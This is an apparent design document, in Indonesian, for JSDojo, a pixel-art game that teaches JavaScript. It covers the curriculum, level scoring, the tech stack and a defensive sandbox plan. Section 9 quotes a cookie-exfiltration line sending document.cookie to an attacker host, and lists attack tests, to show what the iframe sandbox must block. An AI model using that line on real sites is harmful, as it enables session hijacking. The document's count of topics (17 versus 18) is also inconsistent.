# Desain Final — JSDojo

**Belajar JavaScript lewat game bertingkat, UI pixel art.**

Versi 3.0 · Menggantikan `PRD.md` v1.0 dan `desain.md` v2.0 · Status: **menunggu persetujuan**

---

## 1. Riwayat dokumen ini, dan kenapa ditulis ulang dua kali

| Versi | Isi | Kenapa salah |
|---|---|---|
| `PRD.md` v1.0 | 800 level, 8 tingkatan | Ditulis **sebelum** pemilik ditanya apa pun |
| `desain.md` v2.0 | 625 level, 25 tingkatan | Salah membaca: "tingkatan = topik", padahal **tingkatan = kesulitan** |
| **Dokumen ini v3.0** | Sesuai jawaban pemilik yang lengkap | — |

Kesalahan **saya**, bukan pemilik. Kedua dokumen lama disimpan sebagai catatan
sejarah, bukan acuan.

---

## 2. Struktur: empat lapis, bukan dua

Ini yang paling sering salah dipahami — termasuk oleh saya. Ada **empat** lapis:

| Lapis | Arti | Jumlah | Contoh |
|---|---|---|---|
| **Tingkatan** | Kemahiran pemain | **2** | PEMULA, MID |
| **Materi** | Topik yang dipelajari | **17** | Variabel, DOM-1, Async-2 |
| **Tahap** | Blok kesulitan di dalam materi | **8** | Level 1–3, 4–6, … |
| **Level** | Satu soal | **25 per materi** | "buat variabel `skor` isi 100" |

```
JSDojo
├─ TINGKATAN PEMULA ......... 9 materi × 25 = 225 level
│  └─ materi "Variabel & tipe data"
│     ├─ Tahap 1 (level 1–3)   : membuat variabel
│     ├─ Tahap 2 (level 4–6)   : teks vs angka
│     ├─ ...
│     └─ Tahap 8 (level 22–24) : gabungan
│        Level 25              : UJIAN materi
└─ TINGKATAN MID ............ 9 materi × 25 = 225 level
```

**Tingkatan = kesulitan**, bukan topik. Materi yang sama bisa muncul di dua
tingkatan dengan bentuk soal berbeda — tapi di desain ini materi PEMULA dan MID
memang dipisah (§3).

---

## 3. Daftar materi lengkap

### 3.1 Tingkatan PEMULA — 9 materi × 25 = **225 level**

Tujuan akhir PEMULA: **bisa memakai JavaScript dasar** — menulis program yang
menghitung, memilih, dan mengulang.

| # | Materi | Tahap nyata | Isi |
|---|---|---|---|
| P1 | Variabel & tipe data | 8 | `let`, `const`, string, number, boolean, `null`, `undefined` |
| P2 | Operator | 7 | Aritmatika, pembanding (`==` vs `===`), logika `&& \|\| !` |
| P3 | Percabangan | 7 | `if`, `else`, `else if`, `switch` |
| P4 | Perulangan | 6 | `for`, `while`, `do...while`, `break`, `continue` |
| P5 | Fungsi dasar | 9 | Membuat, memanggil, parameter, argumen, `return` |
| P6 | Array dasar | 8 | Membuat, indeks, `.length`, `push`, `pop`, `shift`, `unshift` |
| P7 | Object dasar | 7 | Properti, titik vs kurung, object bersarang |
| P8 | Array & Object method | 9 | `map`, `filter`, `find`, `some`, `every`, `reduce`, `sort`, `Object.keys/values/entries` |
| P9 | **Ujian akhir PEMULA** | — | 25 soal mencampur P1–P8, tanpa petunjuk |

### 3.2 Tingkatan MID — 9 materi × 25 = **225 level**

Tujuan akhir MID: **bisa membuat halaman web yang berinteraksi** — mengambil
data, menampilkannya, merespons klik, dan menangani kegagalan.

| # | Materi | Tahap nyata | Isi |
|---|---|---|---|
| M1 | Scope & fungsi lanjutan | 8 | Scope, closure, arrow function, `this` dasar |
| M2 | ES6 modern | 8 | Template literal, destructuring, spread, rest, default parameter |
| M3 | DOM — memilih & mengubah | 10 | `querySelector`, `getElementById`, `textContent`, `innerHTML`, `style`, `classList` |
| M4 | DOM — membuat & menghapus | 8 | `createElement`, `append`, `remove`, `insertBefore` |
| M5 | Event | 10 | `addEventListener`, klik, keyboard, form, validasi, event bubbling |
| M6 | Async-1: Promise | 7 | Promise, `.then`, `.catch`, `async`/`await` |
| M7 | Async-2: `fetch` & JSON | 8 | `fetch`, `JSON.parse`/`stringify`, `try`/`catch`/`finally`, `Promise.all` |
| M8 | Data browser & struktur | 7 | `localStorage`, `Map`, `Set`, `modul` (`import`/`export`) |
| M9 | **Ujian akhir MID** | — | 25 soal mencampur M1–M8 |

### 3.3 Total

| Tingkatan | Materi | Level |
|---|---|---|
| PEMULA | 9 | 225 |
| MID | 9 | 225 |
| | **18 materi** | **450 level** |

---

## 4. Konsekuensi yang harus diterima (jujur)

### 4.1 Kamu menjawab "tidak" pada daftar buang, jadi cakupan melebar

Saya menawarkan membuang 8 hal. Kamu memilih **mempertahankannya**. Akibatnya:

| Hal | Akibat |
|---|---|
| `localStorage`, `Map`, `Set`, modul | Masuk materi **M8** — satu materi baru yang belum direncanakan |
| `closure` | Masuk **M1** — padahal closure sering dianggap materi tingkat lanjut |
| `spread`/`rest`, `destructuring`, arrow function | Masuk **M2** — satu materi baru |
| `async`, `fetch` | Masuk **M6** dan **M7** — dua materi baru |

**Cakupan naik dari "dasar sampai MID" menjadi "dasar sampai lanjutan".**
Totalnya 450 level, bukan 375.

Ini bukan masalah — tapi harus disebut, karena MID sekarang berisi closure dan
async, yang biasanya diajarkan setelah seseorang nyaman dengan DOM. Pemain yang
lulus MID akan **lebih mampu** dari yang awalnya kamu rencanakan.

### 4.2 `class` tetap di luar

Kamu tidak menyebutnya, dan jawaban "tidak" tadi saya baca sebagai berlaku untuk
daftar yang saya tulis. `class` ada di daftar itu, tapi memasukkannya butuh satu
materi penuh (8 tahap) dan levelnya paling sulit. **Saya keluarkan** dan tandai
sebagai keputusan saya (§10). Bantah kalau salah.

### 4.3 Konsekuensi pada MID: modul tidak bisa dijalankan

Materi M8 memuat `import`/`export`. Sandbox desain ini **satu berkas**, jadi
`import` tidak jalan. Karena itu M8 mengajarkan modul **secara konsep**: pemain
diminta menulis dua potong kode di dua kotak (berkas A dan B), dan pemeriksa
mencocokkan pasangannya — tanpa benar-benar menjalankan `import`.

Ini kompromi. Kalau kamu ingin modul benar-benar berjalan, sandbox harus
mendukung banyak berkas — pekerjaan tambahan yang belum saya rencanakan.

---

## 5. Struktur 25 level di dalam satu materi

### 5.1 Bagaimana "8 tahap" menjadi 25 level

| Tahap | Level | Isi |
|---|---|---|
| 1 | 1–3 | Kenalan: satu konsep, satu baris |
| 2 | 4–6 | Konsep kedua, konteks berbeda |
| 3 | 7–9 | Konsep ketiga |
| 4 | 10–12 | Konsep keempat |
| 5 | 13–15 | Konsep kelima |
| 6 | 16–18 | Konsep keenam + gabungan dua konsep |
| 7 | 19–21 | Gabungan tiga konsep |
| 8 | 22–24 | Masalah beberapa langkah |
| Ujian | 25 | Tanpa petunjuk, menilai seluruh materi |

**8 tahap × 3 level = 24, ditambah 1 ujian = 25.** Karena itu setiap materi
**wajib punya tepat 8 tahap** yang benar-benar berbeda. Materi dengan 6 tahap
nyata (seperti Perulangan) mengisi kekosongan dengan **variasi konteks**, bukan
dengan mengulang.

### 5.2 Bedanya 25 level di PEMULA dan di MID

Ini jawaban atas pertanyaan "bagaimana dengan 25 level di MID":

| | PEMULA | MID |
|---|---|---|
| Level 1–3 | **Mengajarkan** konsep baru | **Mengingatkan** materi PEMULA (satu soal) |
| Panjang kode | 1–3 baris | 4–8 baris |
| Bantuan | Kode awal hampir lengkap | Hanya deskripsi hasil |
| Konsep digabung | 1 | 2–3 |
| Bentuk soal | "Isi bagian kosong" | "Buat hasil ini" |

Kalau di MID masih ada level yang mengajarkan dari nol, berarti PEMULA gagal —
dan itu ditolak pagar kualitas (§8).

### 5.3 Kalau 25 tidak cukup

Kamu memberi izin menyesuaikan jumlah level MID. Aturan saya:

| Keadaan | Tindakan |
|---|---|
| Materi punya **≥8 tahap nyata** | 25 level, seragam |
| Materi punya **<8 tahap nyata** | Tetap 25, kekosongan diisi variasi konteks |
| Materi punya **>12 tahap nyata** (mis. DOM) | **Dipecah jadi dua materi** (M3 + M4) — sudah dilakukan |

Dengan aturan ini, **tidak ada satu materi pun yang levelnya lebih atau kurang
dari 25.** Penyesuaian dilakukan dengan memecah materi, bukan dengan mengubah
jumlah level. Alasannya: peta level yang seragam lebih mudah dibaca pemain.

---

## 6. Cara menyusun soal (keputusan C1: cara 2 + 3)

### 6.1 Cara 3 menentukan bentuk soal

| Tingkat bantuan | Level | Pemain mengisi |
|---|---|---|
| Kode lengkap, satu nilai kosong | 1–3 | Satu angka/teks |
| Kode lengkap, satu nama kosong | 4–6 | Satu nama variabel |
| Setengah jadi | 7–12 | Satu baris penuh |
| Hanya komentar penjelas | 13–18 | Beberapa baris |
| Kosong, ada petunjuk | 19–24 | Seluruh solusi |
| Kosong, tanpa petunjuk | 25 | Seluruh solusi, kasus baru |

### 6.2 Cara 2 menjadi pagar otomatis

Setiap soal diberi skor dari 4 sumbu:

| Sumbu | 0 poin | 1 poin | 2 poin | 3 poin |
|---|---|---|---|---|
| Jumlah langkah | 1 | 2–3 | 4–5 | 6+ |
| Bantuan | Kode hampir lengkap | Setengah | Komentar saja | Kosong |
| Konsep digabung | 1 | 2 | 3 | 4+ |
| Kebebasan cara | 1 cara benar | 2–3 cara | Banyak cara | Dinilai hasil akhir saja |

Total maksimum 12. **Skor level harus naik monoton dalam satu materi.** Level 6
yang skornya lebih rendah dari Level 5 **ditolak tes** (§8).

### 6.3 Contoh nyata — materi P1 (Variabel & tipe data)

| Level | Skor | Soal |
|---|---|---|
| 1 | 1 | `let skor = ___` → isi 100. Kode lain sudah ada. |
| 2 | 2 | Sama, konteks berbeda: `let umur = ___` → 17 |
| 3 | 2 | `let nama = ___` → `"Budi"` (teks, bukan angka) |
| 4 | 3 | Kode lengkap kecuali **nama variabel**: `let ___ = 100` |
| 5 | 3 | Dua variabel, isi keduanya |
| 6 | 4 | Kenali tipe: `let x = true` → variabel `x` bertipe apa? |
| **12** | **5** | **`let harga = 5000` dan `let jumlah = 3`. Tampilkan total `harga * jumlah` sebagai `15000`. Kode awal hanya komentar.** |
| 18 | 7 | Tiga variabel (nama, harga, jumlah), hitung total, tampilkan kalimat `Budi membeli 3 barang seharga 15000` |
| 24 | 9 | Hitung rata-rata 4 nilai, tampilkan dengan 2 desimal, tanpa kode awal |
| 25 | 10 | **Ujian**: dari 3 variabel mentah, hasilkan ringkasan belanja. Tanpa petunjuk. |

Level 12 adalah **kalibrasi** — saya yang memilih, karena kamu tidak menjawab
pertanyaan C2. Dua variabel, satu operasi, kode awal kosong. Boleh dibantah.

---

## 7. Arsitektur teknis

### 7.1 Bahasa: TypeScript, **bukan Rust**

Pemilik menyebut Rust karena ingin "cepat". Ini dijawab terus terang:

**Rust tidak bisa menjadi backend di Vercel.** Vercel menjalankan Node.js dan
Serverless Functions JavaScript/TypeScript. Rust hanya bisa hadir sebagai
WebAssembly di browser — dan di sana ia tidak mempercepat apa pun yang
dikerjakan aplikasi ini.

Beban kerja sebenarnya:

| Pekerjaan | Lokasi | Berat |
|---|---|---|
| Menjalankan kode pemain | Browser pemain | puluhan baris |
| Memeriksa hasil | Browser pemain | beberapa perbandingan |
| Memuat materi | Server | satu baca |
| Menyimpan progres | Server | satu tulis |

Yang butuh perhatian adalah **keamanan sandbox**, dan itu dicapai lewat desain,
bukan lewat bahasa.

### 7.2 Tumpukan

| Lapisan | Pilihan | Alasan |
|---|---|---|
| Kerangka | Next.js 16 + TypeScript | Deploy Vercel gratis; sama seperti LaprakGen |
| Gaya | Tailwind CSS | Cepat, konsisten |
| Database | PostgreSQL Neon (free) | 0,5 GB gratis |
| ORM | Prisma 7 | Sudah terbukti di LaprakGen |
| Auth | Auth.js v5 + Google | Sudah terbukti di LaprakGen |
| Sandbox | `<iframe sandbox="allow-scripts">` + Web Worker | Isolasi ganda (§9) |
| Editor | CodeMirror 6 | Ringan, sorot JS, gratis |

**Tidak dipakai:** Docker, Redis, layanan berbayar apa pun.

### 7.3 Model data

```prisma
model User {
  id          String    @id @default(cuid())
  email       String    @unique
  name        String?
  image       String?
  tingkatan   Int       @default(1)   // 1 = PEMULA, 2 = MID
  xp          Int       @default(0)
  progres     Progres[]
}

model Materi {
  id       String  @id @default(cuid())
  tingkatan Int                       // 1 = PEMULA, 2 = MID
  urutan   Int                        // 1..9
  kode     String                     // "P1", "M3"
  nama     String
  tujuan   String
  levels   Level[]
  @@unique([tingkatan, urutan])
}

model Level {
  id          String  @id @default(cuid())
  materiId    String
  nomor       Int                     // 1..25
  judul       String
  instruksi   String
  kodeAwal    String
  solusiAcuan String                  // WAJIB: dipakai tes §8
  pemeriksa   Json                    // data, bukan kode
  skor        Json                    // {langkah,bantuan,konsep,kebebasan}
  petunjuk    String[]                // tepat 3
  xp          Int     @default(10)
  materi      Materi  @relation(fields: [materiId], references: [id])
  @@unique([materiId, nomor])
}

model Progres {
  id         String   @id @default(cuid())
  userId     String
  levelId    String
  selesaiPada DateTime @default(now())
  user       User     @relation(fields: [userId], references: [id], onDelete: Cascade)
  level      Level    @relation(fields: [levelId], references: [id])
  @@unique([userId, levelId])
}
```

`pemeriksa` berbentuk **data**, bukan kode bebas:

```json
{ "tipe": "console", "urutan": ["15000"] }
{ "tipe": "nilai", "nama": "total", "harapan": 15000 }
{ "tipe": "dom", "selektor": "#kotak", "harapan": { "warna": "biru", "lebar": 100 } }
```

Alasan: pemeriksa berbentuk data bisa **ditinjau dan diuji** tanpa menjalankan
apa pun, dan tidak bisa menyelundupkan kode berbahaya ke server.

### 7.4 Rute

| Rute | Isi |
|---|---|
| `/` | Pembuka pixel art |
| `/tingkat` | Dua tingkatan + status |
| `/tingkat/[n]` | 9 materi + progres masing-masing |
| `/materi/[kode]` | 25 level |
| `/level/[id]` | Editor + target + pemeriksa |
| `/profil` | XP, tingkatan, progres |

---

## 8. Pagar kualitas level

Setiap level harus lulus **enam** tes sebelum masuk database:

| # | Tes | Gagal berarti |
|---|---|---|
| 1 | `solusiAcuan` **lulus** `pemeriksa` | Pemeriksanya salah, bukan pemainnya |
| 2 | 3 jawaban keliru yang wajar **gagal** | Pemeriksa terlalu longgar |
| 3 | `skor` level **naik** dibanding nomor sebelumnya | Kesulitan tidak bertahap |
| 4 | `petunjuk` tepat 3, tidak kosong | Petunjuk tidak berguna |
| 5 | Materi MID tidak mengajarkan ulang materi PEMULA dari nol | PEMULA gagal |
| 6 | Level 25 berisi `petunjuk` kosong di aplikasi | Ujian tidak boleh dibantu |

Tes 1 dan 2 yang paling penting. Tanpa keduanya, 450 level bisa saja semuanya
salah nilai dan tidak ada yang menyadarinya.

---

## 9. Keamanan sandbox — bagian paling kritis

Kode pemain berjalan di **halaman yang sama** dengan sesi login. Tanpa isolasi,
baris ini cukup untuk mencuri akun:

```js
fetch("https://situs-penyerang.com/?c=" + document.cookie);
```

### Empat lapis

| Lapis | Cara | Mencegah |
|---|---|---|
| 1 | `<iframe sandbox="allow-scripts">` **tanpa** `allow-same-origin` | Akses cookie, localStorage, DOM induk |
| 2 | Kode di **Web Worker** | Halaman membeku saat loop tak berujung |
| 3 | CSP `connect-src 'none'` di dalam iframe | Mengirim data keluar |
| 4 | Batas waktu **3 detik**, worker dimatikan paksa | Loop tak berujung |

Lapis 1 adalah kuncinya: tanpa `allow-same-origin`, iframe mendapat origin unik
dan tidak bisa membaca apa pun milik aplikasi induk.

### Tes serangan yang WAJIB lulus

| Serangan | Harapan |
|---|---|
| `document.cookie` | gagal, tidak merusak apa pun |
| `fetch("https://luar.com")` | diblokir |
| `while(true){}` | mati setelah 3 detik, UI tetap hidup |
| `parent.document` | ditolak |

**Tahap 1 dikerjakan sebelum tahap lain.** Tanpa sandbox aman, 450 level di
atasnya tidak layak dibangun.

---

## 10. Yang saya putuskan sendiri (boleh dibantah)

| Keputusan | Alasan |
|---|---|
| Nama **JSDojo** | Dari jawaban E1 pemilik |
| `class` di luar cakupan | Kamu tidak menyebutnya; butuh materi penuh dan paling sulit |
| Level 12 materi P1 = dua variabel + satu operasi | Kalibrasi, karena C2 tidak dijawab |
| Materi dipecah daripada levelnya ditambah | Peta level seragam lebih mudah dibaca |
| M8 mengajarkan modul secara konsep, tidak dijalankan | Sandbox satu berkas |
| Login ditawarkan setelah Level 5 | Jawaban D2 pemilik |
| Level tidak bisa dilompati | Jawaban D1 pemilik |
| Bahasa Indonesia; istilah kode tetap Inggris | Jawaban E2 pemilik |

---

## 11. Tingkah laku pemain

| Aturan | Perilaku |
|---|---|
| Level berurutan | Level 6 terkunci sampai Level 5 selesai |
| Materi berurutan | Materi P2 terkunci sampai P1 tuntas |
| Tingkatan berurutan | MID terkunci sampai ujian PEMULA lulus |
| Belum login | Progres di localStorage; 5 level pertama bisa dimainkan |
| Login Google | Progres browser **diunggah** ke akun, lalu dihapus dari browser |
| Sudah login | Progres dari database; bisa dilanjutkan di perangkat lain |

Progres tanpa login **dipindahkan**, bukan dibuang. Membuangnya berarti
menghukum pemain karena mau mendaftar.

---

## 12. UI pixel art

1. Tidak ada satu layar pun berupa halaman web biasa.
2. Maskot hadir dan bisa diklik di setiap layar.
3. Font pixel, `image-rendering: pixelated`, palet 8–12 warna kontras tinggi.
4. Umpan balik visual < 100 ms untuk setiap tombol.

Layar wajib: pembuka, peta tingkatan, peta materi, peta level, level, berhasil,
gagal, materi selesai, ujian tingkatan selesai, profil.

---

## 13. Urutan pengerjaan

| Tahap | Isi | Selesai bila |
|---|---|---|
| 0 | Kerangka Next.js, pixel art dasar, deploy Vercel | Halaman pembuka tampil di domain |
| 1 | **Sandbox + pemeriksa + 4 tes serangan** | 4/4 tes §9 lulus |
| 2 | Editor + panel target + alur level | Satu level bisa dimainkan ujung ke ujung |
| 3 | Materi P1 utuh (25 level) + pagar §8 | 25 level lulus 6 tes |
| 4 | Progres, XP, login, unggah progres browser | Progres bertahan ganti perangkat |
| 5 | Materi P2–P9 (200 level) | — |
| 6 | Materi M1–M4 (100 level) | — |
| 7 | Materi M5–M9 (125 level) | — |

**Materi P1 dikerjakan paling awal, bukan P9.** Alasannya: P1 adalah materi yang
paling kamu kenal (kamu baru melewatinya), jadi paling mungkin ditulis dengan
benar. Kalau P1 salah, seluruh pola penulisan ikut salah.

---

## 14. Risiko

| Risiko | Dampak | Penanganan |
|---|---|---|
| **Sandbox bocor** | Akun pemain diambil alih | 4 lapis §9 + tes serangan |
| **Pemeriksa salah nilai** | Pemain frustrasi, kepercayaan hilang | Pagar §8 tes 1 & 2 |
| **450 level tidak selesai** | Janji tidak ditepati | Urutan §13; berhenti di P1 pun tetap bisa dipakai |
| **Materi diulang tanpa sadar** | Pemain bosan | Pagar §8 tes 3 & 5 |
| **Modul tidak bisa dijalankan** | M8 terasa tiruan | Diakui di §4.3; konsep diajarkan, eksekusi tidak |
| **Batas waktu Vercel** | Halaman gagal saat ramai | Penilaian di browser; server hanya baca/tulis baris |

---

## 15. Pola penulisan level (agar 450 level mungkin)

Menulis 450 level satu per satu = **±110 jam**. Tidak realistis untuk satu orang
yang sedang belajar.

**Resep:** satu level ditulis sebagai pola berparameter lalu direplikasi.

```
Resep: "hitung dan tampilkan"
Parameter: { namaVariabel, angkaAwal, angkaAkhir, operasi }
Hasil: 6 level berbeda dengan konteks berbeda
```

Target: **±70 resep × 6–7 variasi = 450 level.**

Yang ditinjau manusia adalah **resepnya** (±70), bukan 450 level. Kualitas tetap
terjaga karena yang berbeda antar-variasi hanya angka dan nama.

---

## 16. Di luar cakupan

- HTML dan CSS (menyusul setelah JavaScript utuh)
- `class` (lihat §10)
- Level buatan pengguna
- Menjalankan kode pengguna lain
- AI sebagai penilai
- Papan peringkat, lencana, pembayaran
- Aplikasi seluler native

---

## 17. Pertanyaan terbuka

1. **Apakah `class` benar dikeluarkan?** Kalau tidak, perlu satu materi
   tambahan (25 level, 8 tahap).
2. **Lihat §4.1** — cakupan sekarang lebih luas dari "dasar sampai MID". Kalau
   itu tidak diinginkan, materi M6–M8 bisa ditunda.
